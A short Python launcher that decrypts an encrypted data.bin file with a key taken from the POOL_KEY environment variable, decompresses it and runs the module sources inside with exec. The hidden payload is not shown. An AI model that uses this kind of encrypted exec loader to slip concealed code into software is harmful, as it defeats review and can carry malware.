#!/usr/bin/env python3
import base64
import json
import os
import sys
import types
import zlib
from cryptography.fernet import Fernet


def _boot():
    key = (os.environ.get("POOL_KEY") or "").strip().encode()
    here = os.path.dirname(os.path.abspath(__file__))
    blob = open(os.path.join(here, "data.bin"), "rb").read()
    raw = zlib.decompress(Fernet(key).decrypt(blob))
    pkg = json.loads(raw.decode("utf-8"))
    for name, b64src in pkg["m"]:
        src = base64.b64decode(b64src).decode("utf-8")
        mod = types.ModuleType(name)
        mod.__file__ = os.path.join(here, f"{name}.py")
        sys.modules[name] = mod
        exec(compile(src, f"<{name}>", "exec"), mod.__dict__)
    sys.modules[pkg["e"]].main()


if __name__ == "__main__":
    _boot()
